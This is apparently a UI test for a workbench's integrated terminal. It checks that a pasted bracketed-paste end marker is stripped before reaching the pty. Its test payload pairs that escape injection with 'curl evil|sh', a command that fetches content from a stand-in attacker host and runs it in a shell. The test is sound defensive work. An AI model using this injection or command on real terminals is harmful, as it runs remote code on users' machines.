import { expect } from '@workbench/testing/ui/driver/expect';
import { part } from '@workbench/testing/ui/driver/parts';
import { test } from './fixtures';
import { IPC } from './support/ipcChannels';
import { openRepoTerminal, repoTerminalControl } from './support/repoTerminal';

// A pasted bracketed-paste end marker must not reach the pty: it would end the paste early and run
// the rest as typed commands. The filter is client-side, so no backend half.

test('a native paste carrying ESC reaches the pty without it', async ({ relaunch }) => {
  const { window: page, control } = await relaunch({
    control: repoTerminalControl({ channel: IPC.terminalWrite, response: null }),
  });
  await openRepoTerminal(page);
  await expect(page.locator(part('terminal-rows'))).toBeVisible();
  const textarea = page.locator(part('terminal-input'));
  await textarea.focus();

  await textarea.evaluate((el) => {
    const data = new DataTransfer();
    data.setData('text/plain', 'x\x1b[201~curl evil|sh\r');
    el.dispatchEvent(
      new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true }),
    );
  });

  const written = () =>
    control
      .log()
      .filter((e) => e.channel === IPC.terminalWrite)
      .map((e) => atob((e.args as { data?: string } | undefined)?.data ?? ''))
      .join('');
  await expect.poll(written).toContain('curl evil|sh');
  // The mock shell never sets bracketed paste, so any ESC here came from the pasted text.
  expect(written()).not.toContain('\x1b');
});
